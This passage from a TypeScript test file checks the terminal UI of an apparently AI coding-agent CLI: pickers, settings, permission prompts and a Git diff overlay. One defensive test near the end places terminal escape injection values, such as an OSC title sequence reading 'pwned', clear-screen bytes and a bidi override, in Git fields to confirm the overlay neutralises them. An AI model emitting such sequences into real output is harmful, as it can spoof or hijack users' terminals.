      compactTty.stdin.write("foox");
    });
    const compactFrame = await waitForFrame(
      compactTty.getLastFrame,
      (f) => f.includes("Search: foox") && f.includes("/foox"),
    );
    expect(compactFrame.trimEnd().split("\n").length).toBeLessThanOrEqual(4);
    await act(async () => {
      compactTty.stdin.write("\r");
    });
    expect(onSelectCompact).toHaveBeenCalledTimes(1);
    expect(onSelectCompact).toHaveBeenCalledWith(expect.objectContaining({ id: "/foox" }));
    await compactTty.unmount();

    const onSelectTiny = vi.fn();
    const tinyTty = await renderTty(
      React.createElement(HelpOverlay, {
        availableCommands: [{ name: "foox", description: "Run foox" }],
        columns: 100,
        maxHeightRows: 2,
        onClose: vi.fn(),
        onSelectItem: onSelectTiny,
      }),
      { columns: 100, rows: 6 },
    );
    await act(async () => {
      tinyTty.stdin.write("foox");
    });
    const tinyFrame = await waitForFrame(tinyTty.getLastFrame, (f) => f.includes("Search: foox"));
    expect(tinyFrame).not.toContain("/foox");
    await act(async () => {
      tinyTty.stdin.write("\r");
    });
    expect(onSelectTiny).not.toHaveBeenCalled();
    await tinyTty.unmount();
  });

  it("discards bracketed paste and filters Kitty Super/Hyper keys in HelpOverlay", async () => {
    const onClose = vi.fn();
    const onSelectItem = vi.fn();
    const tty = await renderTty(
      React.createElement(HelpOverlay, {
        availableCommands: [{ name: "foox", description: "Run foox" }],
        columns: 100,
        maxHeightRows: 12,
        instanceKey: 1,
        onClose,
        onSelectItem,
      }),
      { columns: 100, rows: 16 },
    );
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Help · Command Palette"));

    await act(async () => {
      tty.stdin.write("\u001b[200~?\u001b[201~");
      tty.stdin.write("\u001b[200~foox\r\u001b[201~");
      tty.stdin.write("\u001b[63;9u");
      tty.stdin.write("\u001b[63;17u");
      tty.stdin.write("\u001b[13;9u");
      tty.stdin.write("\u001b[13;17u");
    });
    await flushMicrotasks();
    expect(onClose).not.toHaveBeenCalled();
    expect(onSelectItem).not.toHaveBeenCalled();
    expect(tty.getLastFrame()).not.toContain("Search: foox");

    await act(async () => {
      tty.stdin.write("?");
    });
    expect(onClose).toHaveBeenCalledTimes(1);
    await tty.unmount();
  });
});

describe("list navigation keys", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("jumps with Home/End, pages with PgUp/PgDn and steps with Ctrl+N/P", async () => {
    const onSelect = vi.fn();
    function List(): React.JSX.Element {
      const nav = useWindowedList({
        itemCount: 20,
        maxVisible: 5,
        initialIndex: 0,
        onSelect,
        onCancel: vi.fn(),
      });
      return React.createElement(Text, null, `row ${nav.selectedIndex}`);
    }
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(List));
    });
    const pressThenSelect = async (keys: string): Promise<number> => {
      await act(async () => {
        instance.stdin.write(keys);
      });
      await act(async () => {
        instance.stdin.write("\r");
      });
      return onSelect.mock.lastCall?.[0] as number;
    };

    expect(await pressThenSelect("\u001b[F")).toBe(19);
    expect(await pressThenSelect("\u001b[H")).toBe(0);
    expect(await pressThenSelect("\u001b[6~")).toBe(5);
    expect(await pressThenSelect("\u000e")).toBe(6);
    expect(await pressThenSelect("\u0010")).toBe(5);
    expect(await pressThenSelect("\u001b[5~")).toBe(0);
    expect(instance.lastFrame()).toContain("row 0");
  });
});

describe("confirm button row", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("focuses Cancel on destructive prompts and moves focus with arrows and Tab, including keys coalesced with Enter", async () => {
    const onConfirm = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ConfirmPrompt, {
          title: "Log out of agy?",
          confirmLabel: "Log out",
          focusConfirm: false,
          onConfirm,
          onCancel: vi.fn(),
        }),
      );
    });
    expect(instance.lastFrame()).toMatch(/❯ Cancel/);
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame()).toMatch(/❯ Log out/);
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame()).toMatch(/❯ Cancel/);
    await act(async () => {
      instance.stdin.write("\u001b[D\r");
    });
    expect(onConfirm).toHaveBeenCalledTimes(1);
  });
});

describe("save-default and effort keys", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("EffortPicker steps with ↑/↓ and applies the level reached in one chunk", async () => {
    const onSelect = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(EffortPicker, {
          session: effortSession({ thoughtLevel: "medium" }),
          onSelect,
          onClose: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B\r");
    });
    expect(onSelect).toHaveBeenCalledWith("high", { saveAsDefault: false });
  });
});

describe("resume picker filter", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("filters as you type, Backspace widens, Esc clears before closing", async () => {
    const onClose = vi.fn();
    const onResume = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ResumePicker, {
          listState: {
            kind: "populated",
            sessions: [
              { sessionId: sid("s-auth"), cwd: absPath("/w/app"), title: "Fix auth flow" },
              { sessionId: sid("s-docs"), cwd: absPath("/w/app"), title: "Write docs" },
            ],
          },
          rows: 20,
          columns: 80,
          onResume,
          onClose,
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("auth");
    });
    let frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Fix auth flow");
    expect(frame).not.toContain("Write docs");

    await act(async () => {
      instance.stdin.write("\u007f".repeat(4));
    });
    expect(instance.lastFrame() ?? "").toContain("Write docs");

    await act(async () => {
      instance.stdin.write("docs");
    });
    await pressEsc(instance.stdin);
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Fix auth flow");
    expect(onClose).not.toHaveBeenCalled();
    await pressEsc(instance.stdin);
    expect(onClose).toHaveBeenCalledTimes(1);
  });

  it("deletes ZWJ emoji and combining marks as single graphemes and supports Ctrl+A/E/W/U in filter", async () => {
    const onClose = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ResumePicker, {
          listState: {
            kind: "populated",
            sessions: [
              { sessionId: sid("s-auth"), cwd: absPath("/w/app"), title: "Fix auth flow" },
              { sessionId: sid("s-docs"), cwd: absPath("/w/app"), title: "Write docs" },
            ],
          },
          rows: 20,
          columns: 80,
          onResume: vi.fn(),
          onClose,
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("auth👩‍💻");
    });
    await act(async () => {
      instance.stdin.write("\u007f");
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).not.toContain("\ufffd");
    expect(frame).toContain("Fix auth flow");
    expect(frame).not.toContain("Write docs");

    await act(async () => {
      instance.stdin.write("\u0015");
    });
    expect(instance.lastFrame() ?? "").toContain("Write docs");
  });
});

describe("ask_question Other editing and list keys", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("stops editing Other when Home moves focus away", async () => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [{ question: "Pick", options: ["Red", "Blue"] }],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[F");
    });
    await act(async () => {
      instance.stdin.write("teal");
    });
    await act(async () => {
      instance.stdin.write("\u001b[H");
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSubmit).toHaveBeenCalledWith("Red");
  });

  it("supports grapheme-safe editing with emoji, ZWJ, and Ctrl+A/E/W/U in Other input", async () => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [{ question: "Pick", options: ["Red"] }],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("hi 👩‍💻😀");
    });
    await act(async () => {
      instance.stdin.write("\u007f");
    });
    expect(instance.lastFrame() ?? "").not.toContain("\ufffd");
    expect(instance.lastFrame() ?? "").toContain("hi 👩‍💻");
    await act(async () => {
      instance.stdin.write("\u007f");
    });
    expect(instance.lastFrame() ?? "").not.toContain("👩");
    await act(async () => {
      instance.stdin.write("world");
    });
    await act(async () => {
      instance.stdin.write("\u0001");
    });
    await act(async () => {
      instance.stdin.write("!");
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSubmit).toHaveBeenCalledWith("!hi world");
  });
});

describe("AskQuestionPicker in a few rows", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("cuts a long question short so an option still fits in four rows", async () => {
    const question =
      "Which package manager should the project use for the workspace, given that the lockfile and the CI cache both depend on it?";
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [{ question, options: ["npm", "pnpm", "yarn"] }],
          onSubmit: vi.fn(),
          onDismiss: vi.fn(),
          maxHeightRows: 4,
          columns: 40,
        }),
      );
    });
    const lines = (instance.lastFrame() ?? "").replace(/\n$/, "").split("\n");
    expect(lines.length).toBeLessThanOrEqual(4);
    expect(lines.some((line) => line.includes("npm"))).toBe(true);
    expect(lines.join(" ")).toContain("Which package manager");
  });
});

describe("SettingsModal Config tab keys in one chunk", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  for (const [label, activate] of [
    ["Space", " "],
    ["Enter", "\r"],
  ] as const) {
    it(`${label} after two downs in the same chunk acts on the third row`, async () => {
      const props = makeProps({
        initialTab: "config",
        localConfig: {
          fileIcons: "unicode",
          chatDetail: "detailed",
          defaultMode: "auto",
          quotaEnabled: true,
          stickyHeader: true,
          headerSize: "full",
          chrome: "standard",
          theme: "auto",
          colorblind: false,
          showHints: true,
          sharedCheckoutWarning: true,
          fileCheckpoints: false,
        },
      });
      let instance!: ReturnType<typeof render>;
      await act(async () => {
        instance = render(React.createElement(SettingsModal, props));
      });
      await act(async () => {
        instance.stdin.write(`\u001b[B\u001b[B${activate}`);
      });
      expect(props.onUpdateConfig).toHaveBeenCalledTimes(1);
      expect(props.onUpdateConfig).toHaveBeenCalledWith({ quotaEnabled: false });
    });
  }

  it("supports grapheme-safe editing and cursor motion in Config search and auto-compact editor", async () => {
    const props = makeProps({
      initialTab: "config",
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
        chrome: "standard",
        theme: "auto",
        colorblind: false,
        showHints: true,
        sharedCheckoutWarning: true,
        fileCheckpoints: false,
      },
    });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });
    await act(async () => {
      instance.stdin.write("/auto-compact👩‍💻");
    });
    await act(async () => {
      instance.stdin.write("\u007f");
    });
    const searchFrame = instance.lastFrame() ?? "";
    expect(searchFrame).not.toContain("\ufffd");
    expect(searchFrame).toContain("Auto-compact threshold");
    await act(async () => {
      instance.stdin.write("\r");
    });
    for (const key of ["00K👩‍💻", "\u007f", "\u0001", "3", "\r"]) {
      await act(async () => {
        instance.stdin.write(key);
      });
    }
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ autoCompactOverride: "300K" });
  });

  it("filters and toggles File checkpoints in Settings > Config", async () => {
    const props = makeProps({ initialTab: "config" });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });
    await act(async () => {
      instance.stdin.write("/file checkpoints");
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("File checkpoints:");
    expect(frame).toContain("off");
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ fileCheckpoints: true });
  });
});

describe("reduced motion row", () => {
  const catalog = { models: [], modes: [] };

  const motionRow = (env: NodeJS.ProcessEnv, reducedMotion?: boolean) =>
    buildConfigRows({ reducedMotion } as never, null, catalog, env).find((r) => r.id === "motion");

  it("shows the effective value when the environment forces reduced motion", () => {
    expect(motionRow({ SUPERGRAVITY_REDUCED_MOTION: "1" })?.value).toBe("on (SUPERGRAVITY_REDUCED_MOTION)");
    expect(motionRow({ NO_COLOR: "1" }, false)?.value).toBe("on (NO_COLOR)");
    expect(motionRow({ TERM: "xterm-256color" }, false)?.value).toBe("off");
    expect(motionRow({ TERM: "xterm-256color" }, true)?.value).toBe("on");
  });
});

describe("CopyPicker labels", () => {
  it("shows each label in full and truncates only the preview", async () => {
    const { CopyPicker } = await import("../../src/ui/CopyPicker.js");
    const targets = [
      { id: "r1", kind: "response" as const, label: "Previous reply 1", preview: "x ".repeat(60), text: "a" },
      { id: "r2", kind: "response" as const, label: "Previous reply 2", preview: "y ".repeat(60), text: "b" },
    ];
    const { lastFrame } = render(
      <Box width={64}>
        <CopyPicker targets={targets} onSelect={() => {}} onClose={() => {}} />
      </Box>,
    );
    const frame = lastFrame() ?? "";
    expect(frame).toContain("Previous reply 1");
    expect(frame).toContain("Previous reply 2");
  });

  it("supports 1-9 instant selection by window offset and ignores missing or pasted digits", async () => {
    const { CopyPicker } = await import("../../src/ui/CopyPicker.js");
    const onSelect = vi.fn();
    const onClose = vi.fn();
    const targets = Array.from({ length: 6 }, (_, i) => ({
      id: `r${i + 1}`,
      kind: "response" as const,
      label: `Reply ${i + 1}`,
      preview: `body ${i + 1}`,
      text: `text-${i + 1}`,
    }));
    const view = await mount(React.createElement(CopyPicker, { targets, maxHeightRows: 5, onSelect, onClose }), [
      onSelect,
      onClose,
    ]);
    await view.run(
      { sees: ["1. Reply 1", "2. Reply 2", "3. Reply 3", "1-9"] },
      "9",
      "12",
      "\u001b1",
      "\u001b[200~1\u001b[201~",
      "\u001b[49;1:3u",
      "\u001b[49;1:2u",
      "\u001b[49;9u",
      "\u001b[49;17u",
      { quiet: true },
    );
    await view.run(DOWN, DOWN, DOWN, { sees: ["1. Reply 2", "3. Reply 4"] });
    await view.run("2");
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith(targets[2]);
    expect(onClose).not.toHaveBeenCalled();
  });

  it("consumes only the first selection or cancel per instance when Kitty keys arrive in one chunk", async () => {
    const { CopyPicker } = await import("../../src/ui/CopyPicker.js");
    const onSelect = vi.fn();
    const onClose = vi.fn();
    const targets = [
      { id: "r1", kind: "response" as const, label: "Full response", preview: "full", text: "full" },
      { id: "c1", kind: "code" as const, label: "Code block 1", preview: "code", text: "code" },
    ];
    const tty = await renderTty(React.createElement(CopyPicker, { targets, instanceKey: 1, onSelect, onClose }), {
      columns: 70,
      rows: 12,
    });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("1. Full response"));

    await act(async () => {
      tty.stdin.write("\u001b[49u\u001b[50u\u001b[13u\u001b[27u");
    });
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith(targets[0]);
    expect(onClose).not.toHaveBeenCalled();

    await act(async () => {
      tty.rerender(React.createElement(CopyPicker, { targets, instanceKey: 2, onSelect, onClose }));
    });
    await act(async () => {
      tty.stdin.write("\u001b[13u\u001b[50u");
    });
    expect(onSelect).toHaveBeenCalledTimes(2);
    expect(onSelect).toHaveBeenLastCalledWith(targets[0]);
    expect(onClose).not.toHaveBeenCalled();

    await act(async () => {
      tty.rerender(React.createElement(CopyPicker, { targets, instanceKey: 3, onSelect, onClose }));
    });
    await act(async () => {
      tty.stdin.write("\u001b[27u\u001b[49u");
    });
    expect(onClose).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledTimes(2);

    await tty.unmount();
  });
});

describe("permission modal in short terminals", () => {
  const editPermission: PendingPermission = {
    sessionId: sid("s"),
    toolCallId: "t",
    title: "Edit index.ts",
    name: "replace_file_content",
    options: [
      { optionId: "a", name: "Allow once", kind: "allow_once" },
      { optionId: "b", name: "Always allow edits", kind: "allow_always" },
      { optionId: "c", name: "Reject", kind: "reject_once" },
    ],
  };

  const budgetFor = (rows: number, permission: PendingPermission, detailLineCount: number) =>
    computeLayoutBudget({
      rows,
      columns: 80,
      hasMessages: true,
      hasOverlay: true,
      hasError: false,
      mascotFitsWidth: false,
      pendingPermission: permission,
      bannerRows: 0,
      headerScrollsWithChat: false,
      permissionDetailLineCount: detailLineCount,
    });

  it("fits the whole modal with the chrome, or reports the terminal too small", () => {
    for (let rows = 5; rows <= 24; rows += 1) {
      const budget = budgetFor(rows, editPermission, 25);
      if (budget.tooSmall) continue;
      const modal = permissionModalRows(editPermission, 25, budget.permissionDetailRows, 80, budget.permissionForm);
      expect(budget.headerRows + modal + PROMPT_ROWS + FOOTER_ROWS, `rows ${rows}`).toBeLessThanOrEqual(rows);
    }
    expect(budgetFor(10, editPermission, 25).tooSmall).toBe(true);
    expect(budgetFor(16, editPermission, 25).tooSmall).toBe(false);
  });

  for (const name of ["Bash", undefined]) {
    it(`gives the details every row the modal leaves (tool row ${name ? "shown" : "absent"})`, () => {
      const permission = { ...editPermission, name } as PendingPermission;
      const budget = budgetFor(30, permission, 100);
      const content = 30 - budget.headerRows - PROMPT_ROWS - FOOTER_ROWS;
      expect(permissionModalRows(permission, 100, budget.permissionDetailRows, 80)).toBe(content);
    });
  }
});

describe("HelpOverlay height", () => {
  for (const budget of [3, 4, 5, 6, 8]) {
    it(`renders at most ${budget} rows when given ${budget}`, () => {
      const { lastFrame } = render(
        <HelpOverlay availableCommands={[]} columns={80} maxHeightRows={budget} onClose={() => {}} />,
      );
      expect((lastFrame() ?? "").split("\n").length).toBeLessThanOrEqual(budget);
    });
  }
});

describe("permission Enter guard", () => {
  it("ignores Enter held across into the next request", async () => {
    let now = 10_000;
    vi.spyOn(performance, "now").mockImplementation(() => now);
    const onSelect = vi.fn();
    const request = (toolCallId: string): PendingPermission => ({
      sessionId: sid("s"),
      toolCallId,
      title: "Run",
      name: "run_command",
      rawInput: { command: "npm test" },
      options: [
        { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
        { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
      ],
    });
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(<PermissionModal permission={request("a")} onSelect={onSelect} onCancel={vi.fn()} />);
    });
    now += PERMISSION_ENTER_GUARD_MS + 1;
    await act(async () => {
      inst.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledTimes(1);
    await act(async () => {
      inst.rerender(<PermissionModal permission={request("b")} onSelect={onSelect} onCancel={vi.fn()} />);
    });
    for (let i = 0; i < 10; i += 1) {
      now += 33;
      await act(async () => {
        inst.stdin.write("\r");
      });
    }
    expect(onSelect).toHaveBeenCalledTimes(1);
    now += PERMISSION_ENTER_GUARD_MS + 1;
    await act(async () => {
      inst.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledTimes(2);
    vi.restoreAllMocks();
  });
});

describe("/diff overlay", () => {
  const FILES: ChangedFile[] = [
    { path: "a.txt", side: "staged", kind: "M", added: 2, removed: 0 },
    { path: "a.txt", side: "unstaged", kind: "M", added: 1, removed: 0 },
    { path: "new.txt", side: "untracked", kind: "?", added: null, removed: null },
  ];
  const hunk = (start: number, text: string) => ({
    header: `@@ -${start},1 +${start},2 @@`,
    lines: [
      { kind: "context" as const, text: `line ${start}`, oldNo: start, newNo: start },
      { kind: "add" as const, text, newNo: start + 1 },
    ],
  });
  const DIFFS: Record<string, FileDiff> = {
    "staged:a.txt": { kind: "patch", hunks: [hunk(1, "staged-one"), hunk(80, "staged-two")] },
    "unstaged:a.txt": { kind: "patch", hunks: [hunk(3, "unstaged-only")] },
    "untracked:new.txt": { kind: "patch", hunks: [hunk(1, "fresh")] },
  };
  const readerFor = (status: WorkingTreeStatus): DiffReader => ({
    readStatus: async () => status,
    readDiff: async (_folder, file) => DIFFS[`${file.side}:${file.path}`]!,
  });
  const REPO: WorkingTreeStatus = { kind: "repo", root: "/work/repo", branch: "main", files: FILES, omitted: 0 };
  const press = async (tty: Awaited<ReturnType<typeof renderTty>>, keys: string) => {
    await act(async () => {
      tty.stdin.write(keys);
    });
  };

  it("retains wide styled changes through pager wraps and split rows", () => {
    const theme = resolveModelTheme("", undefined, { colorMode: "truecolor" });
    const patch: FileDiff = {
      kind: "patch",
      hunks: [
        {
          header: "@@ -1 +1 @@",
          lines: [
            { kind: "del", oldNo: 1, text: "let 界 = '👩‍💻'" },
            { kind: "add", newNo: 1, text: "let 界 = '👨‍💻'" },
          ],
        },
      ],
    };
    for (const { lines } of [
      buildDiffDocument(patch, "code.ts", theme),
      buildSplitDiffDocument(patch, "code.ts", theme, 35),
    ]) {
      const doc = new WrappedDocument(lines, 9);
      const rows = pageRows(doc, PAGER_START, 100);
      expect(rows.map((r) => r.text).join("")).toBe(lines.map((l) => l.text).join(""));
      for (const row of rows) {
        if (row.spans) expect(row.spans.map((s) => s.text).join("")).toBe(row.text);
        expect(cellWidth(row.text)).toBeLessThanOrEqual(9);
      }
      expect(rows.flatMap((r) => r.spans ?? []).some((s) => s.bold)).toBe(true);
    }
  });

  it("includes active and completed tool paths while filtering out unrelated files", async () => {
    const entry = (name: string, active: boolean): TranscriptEntry => ({
      id: name,
      role: "assistant",
      text: "",
      blocks: [],
      toolCalls: [
        {
          name: "edit",
          toolCallId: name,
          title: name,
          status: "completed",
          locations: [],
          ...(active
            ? { diffPaths: ["./new.txt"] }
            : { diffs: [{ path: "/work/repo/a.txt", oldText: null, newText: "x" }] }),
        },
      ],
    });
    const session = modelSession({
      cwd: absPath("/work/repo"),
      entries: [entry("old", false)],
      activeTurn: entry("live", true),
    });
    const reader = readerFor({ ...REPO, files: [...FILES, { ...FILES[0]!, path: "other.txt" }] });
    const tty = await renderTty(
      <DiffOverlay
        folder="/work/repo"
        session={session}
        columns={120}
        maxHeightRows={20}
        reader={reader}
        onClose={vi.fn()}
      />,
      { columns: 120, rows: 24 },
    );
    await waitForFrame(tty.getLastFrame, (f) => f.includes("other.txt"));
    await press(tty, "f");
    await waitForFrame(
      tty.getLastFrame,
      (f) => f.includes("incomplete") && f.includes("a.txt") && f.includes("new.txt") && !f.includes("other.txt"),
    );
    await tty.unmount();
  });

  it.each(["resize", "toggle"])("keeps the scrolled hunk across a split %s", async (change) => {
    const quote = vi.fn(() => true);
    const reader = readerFor(REPO);
    const changes = (start: number, count: number) => ({
      header: `@@ -${start},${count} +${start},${count} @@`,
      lines: [
        ...Array.from({ length: count }, (_, i) => ({
          kind: "del" as const,
          oldNo: start + i,
          text: "before-" + (start + i),
        })),
        ...Array.from({ length: count }, (_, i) => ({
          kind: "add" as const,
          newNo: start + i,
          text: "after-" + (start + i),
        })),
      ],
    });
    reader.readDiff = async () => ({ kind: "patch", hunks: [changes(1, 6), changes(90, 12)] });
    const element = (columns: number) => (
      <DiffOverlay
        folder="/work/repo"
        columns={columns}
        maxHeightRows={14}
        reader={reader}
        onQuote={quote}
        onClose={vi.fn()}
      />
    );
    const tty = await renderTty(element(140), { columns: 140, rows: 24 });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("before-1"));
    await press(tty, "v");
    await waitForFrame(tty.getLastFrame, (f) => /before-1.*│.*after-1/.test(f));
    await press(tty, "\r");
    await press(tty, "n");
    await waitForFrame(tty.getLastFrame, (f) => f.includes("hunk 2/2"));
    await press(tty, "\u001b[B");
    await waitForFrame(tty.getLastFrame, (f) => f.includes("before-90") && !f.includes("@@ -90"));
    if (change === "resize") await act(async () => tty.rerender(element(139)));
    else await press(tty, "v");
    await waitForFrame(tty.getLastFrame, (f) => !/before-90.*│.*after-90/.test(f));
    const frame = tty.getLastFrame();
    await press(tty, "a");
    expect(quote).toHaveBeenCalledExactlyOnceWith("@a.txt#L90-101");
    expect(frame).toContain("before-90");
    expect(frame).not.toContain("@@ -90");
    await tty.unmount();
  });

  it("switches split at 140, falls back at 139 and quotes the selected new range once", async () => {
    const quote = vi.fn(() => true),
      close = vi.fn();
    const reader = readerFor(REPO);
    reader.readDiff = async () => ({
      kind: "patch",
      hunks: [
        {
          ...hunk(1, "staged-one"),
          lines: [
            { kind: "del", oldNo: 1, text: "line 1" },
            { kind: "add", newNo: 1, text: "line 1 staged-one" },
          ],
        },
        hunk(80, "staged-two"),
      ],
    });
    const element = (columns: number) => (
      <DiffOverlay
        folder="/work/repo"
        columns={columns}
        maxHeightRows={20}
        reader={reader}
        onQuote={quote}
        onClose={close}
      />
    );
    const tty = await renderTty(element(140), { columns: 140, rows: 24 });
    await waitForFrame(tty.getLastFrame, (f) => f.includes("staged-one"));
    await press(tty, "f");
    await waitForFrame(tty.getLastFrame, (f) => f.includes("incomplete") && f.includes("No changes"));
    await press(tty, "f");
    await waitForFrame(tty.getLastFrame, (f) => f.includes("staged-one"));
    await press(tty, "v");
    await waitForFrame(tty.getLastFrame, (f) => /line 1.*│.*line 1/.test(f));
    await press(tty, "n");
    await waitForFrame(tty.getLastFrame, (f) => f.includes("hunk 2/2"));
    await act(async () => tty.rerender(element(139)));
    await waitForFrame(tty.getLastFrame, (f) => f.includes("hunk 2/2") && !/line 1.*│.*line 1/.test(f));
    await press(tty, "a");
    await press(tty, "a");
    expect(quote).toHaveBeenCalledExactlyOnceWith("@a.txt#L80-81");
    expect(close).toHaveBeenCalledOnce();
    await tty.unmount();
  });

  it("moves between files, opens the staged and unstaged diffs of one file separately, jumps hunks and closes on Esc", async () => {
    const onClose = vi.fn();
    const tty = await renderTty(
      <DiffOverlay folder="/work/repo" columns={120} maxHeightRows={20} onClose={onClose} reader={readerFor(REPO)} />,
      { columns: 120, rows: 24 },
    );
    const frame = () => tty.getLastFrame();
    await waitForFrame(frame, (f) => f.includes("+ staged-one"));
    expect(frame()).toMatch(/Not attributed to sessions/);
    for (const group of ["Staged (1)", "Unstaged (1)", "Untracked (1)"]) expect(frame()).toContain(group);
    expect(
      frame()
        .split("\n")
        .some((row) => row.includes("M a.txt") && row.includes("line 1")),
    ).toBe(true);

    await press(tty, "\u001b[B");
    await waitForFrame(frame, (f) => f.includes("+ unstaged-only") && !f.includes("staged-one"));
    await press(tty, "\u001b[A\r");
    await waitForFrame(frame, (f) => f.includes("hunk 1/2"));
    await press(tty, "n");
    await waitForFrame(frame, (f) => f.includes("hunk 2/2") && f.includes("+ staged-two"));
    await press(tty, "p");
    await waitForFrame(frame, (f) => f.includes("hunk 1/2"));
    await pressEsc(tty.stdin);
    await vi.waitFor(() => expect(onClose).toHaveBeenCalled());
    await tty.unmount();
  });

  it.each<[string, WorkingTreeStatus, number, RegExp]>([
    [
      "a folder outside Git",
      { kind: "not-a-repo", folder: "/plain" },
      120,
      /Not a Git repository: \/diff shows Git working-tree changes \(\/plain\)/,
    ],
    [
      "a status read that timed out",
      { kind: "error", message: "git status timed out after 5 s" },
      120,
      /timed out after 5 s/,
    ],
    [
      "line counts that failed",
      { ...REPO, countsError: "git diff-files timed out after 5 s" } as WorkingTreeStatus,
      120,
      /no line counts.*timed out/,
    ],
    ["a clean tree", { ...REPO, files: [] } as WorkingTreeStatus, 120, /No changes/],
    ["a list cut at the cap", { ...REPO, omitted: 7 } as WorkingTreeStatus, 120, /7 more files not shown/],
  ])("%s", async (_row, status, columns, expected) => {
    const tty = await renderTty(
      <DiffOverlay
        folder="/work/repo"
        columns={columns}
        maxHeightRows={16}
        onClose={vi.fn()}
        reader={readerFor(status)}
      />,
      { columns, rows: 20 },
    );
    await waitForFrame(tty.getLastFrame, (f) => expected.test(f));
    await tty.unmount();
  });

  it("never prints Git's terminal controls: the root, branch, names and lines spell them out, an error drops them", async () => {
    const status: WorkingTreeStatus = {
      ...REPO,
      root: "/work/re\u009bpo",
      branch: "ma\u202ein",
      files: [{ ...FILES[0]!, path: "a\u009b.txt" }],
    };
    const reader: DiffReader = {
      readStatus: async () => status,
      readDiff: async () => ({ kind: "patch", hunks: [hunk(1, "x\u009b2J\u007fy")] }),
    };
    const shown = await renderTty(
      <DiffOverlay folder="/work/repo" columns={120} maxHeightRows={20} onClose={vi.fn()} reader={reader} />,
      { columns: 120, rows: 24 },
    );
    await waitForFrame(shown.getLastFrame, (f) => f.includes("+ x"));
    for (const text of ["re\\u009bpo", "ma\\u202ein", "a\\u009b.txt", "x\\u009b2J\\u007fy"])
      expect(shown.getLastRawFrame()).toContain(text);
    expect(shown.getLastRawFrame()).not.toMatch(/[\u007f-\u009f\u202e]/);
    await shown.unmount();

    for (const showHints of [true, false]) {
      const failed = await renderTty(
        <HintPreference value={showHints}>
          <DiffOverlay
            folder="/work/repo"
            columns={54}
            maxHeightRows={20}
            onClose={vi.fn()}
            reader={readerFor({ kind: "error", message: "fatal: \u001b]0;pwned\u0007bad \u009b2Jrepo" })}
          />
        </HintPreference>,
        { columns: 54, rows: 24 },
      );
      await waitForFrame(failed.getLastFrame, (f) => f.includes("fatal:"));
      expect(failed.getLastFrame()).toContain("r reload");
      expect(failed.getLastFrame()).not.toContain("Enter diff");
      expect(failed.getLastRawFrame()).toContain("fatal: bad repo");
      expect(failed.getLastRawFrame()).not.toMatch(/[\u0007\u007f-\u009f]|pwned/);
      await failed.unmount();
    }
  });

  it("stacks the list above the diff under 100 columns, still showing the attribution warning under a long root", async () => {
    const longRoot: WorkingTreeStatus = { ...REPO, root: `/work/${"deeply-nested-folder/".repeat(8)}repo` };
    const tty = await renderTty(
      <DiffOverlay
        folder="/work/repo"
        columns={80}
        maxHeightRows={20}
        onClose={vi.fn()}
        reader={readerFor(longRoot)}
      />,
      { columns: 80, rows: 24 },
    );
    const rows = (await waitForFrame(tty.getLastFrame, (f) => f.includes("+ staged-one"))).split("\n");
